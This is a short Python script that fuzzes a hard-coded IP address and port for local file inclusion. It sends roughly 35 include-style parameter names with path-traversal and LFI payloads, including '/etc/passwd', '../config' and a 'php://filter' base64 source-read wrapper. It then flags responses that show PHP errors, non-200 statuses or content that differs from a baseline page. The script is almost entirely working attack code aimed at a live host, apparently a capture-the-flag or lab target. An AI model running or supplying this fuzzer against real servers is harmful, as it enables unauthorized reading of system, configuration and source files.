# -*- coding: utf-8 -*-
"""Fuzz template/include-ish params on front pages for LFI/error leaks."""
import requests, re, hashlib
B = "http://110.42.47.164:32092"
S = requests.Session(); S.headers.update({"Connection": "close"})

def get(path, params=None):
    for _ in range(3):
        try:
            r = S.get(B + path, params=params, timeout=15)
            return r
        except Exception:
            pass
    return None

base = get("/")
bh = hashlib.md5(base.content).hexdigest()
print("baseline / len=%d md5=%s" % (len(base.content), bh))

PARAMS = ["p", "page", "view", "tpl", "template", "theme", "file", "include", "inc",
          "load", "path", "dir", "mod", "action", "do", "op", "mode", "type", "name",
          "slug", "id", "cat", "category", "lang", "layout", "render", "partial",
          "section", "block", "component", "widget", "route", "url", "src", "resource"]
PAYLOADS = ["../config", "../../config", "/etc/passwd", "config", "admin/options",
            "../app/config", "php://filter/convert.base64-encode/resource=index",
            "nope_zzz", ""]

print("\n=== param x payload sweep on /")
hits = []
for prm in PARAMS:
    for pl in PAYLOADS:
        r = get("/", {prm: pl})
        if r is None:
            continue
        t = r.text
        interesting = False
        why = []
        if "Fatal error" in t or "Warning" in t or "Notice" in t:
            interesting = True; why.append("PHPERR")
        if r.status_code != 200:
            interesting = True; why.append(str(r.status_code))
        h = hashlib.md5(r.content).hexdigest()
        if h != bh:
            why.append("DIFF")
        if interesting or len(why) > 1:
            hits.append((prm, pl, r.status_code, len(r.content), why))
            print("  %-10s %-52s %s len=%d %s" % (prm, pl[:52], r.status_code, len(r.content), why))
print("total hits", len(hits))
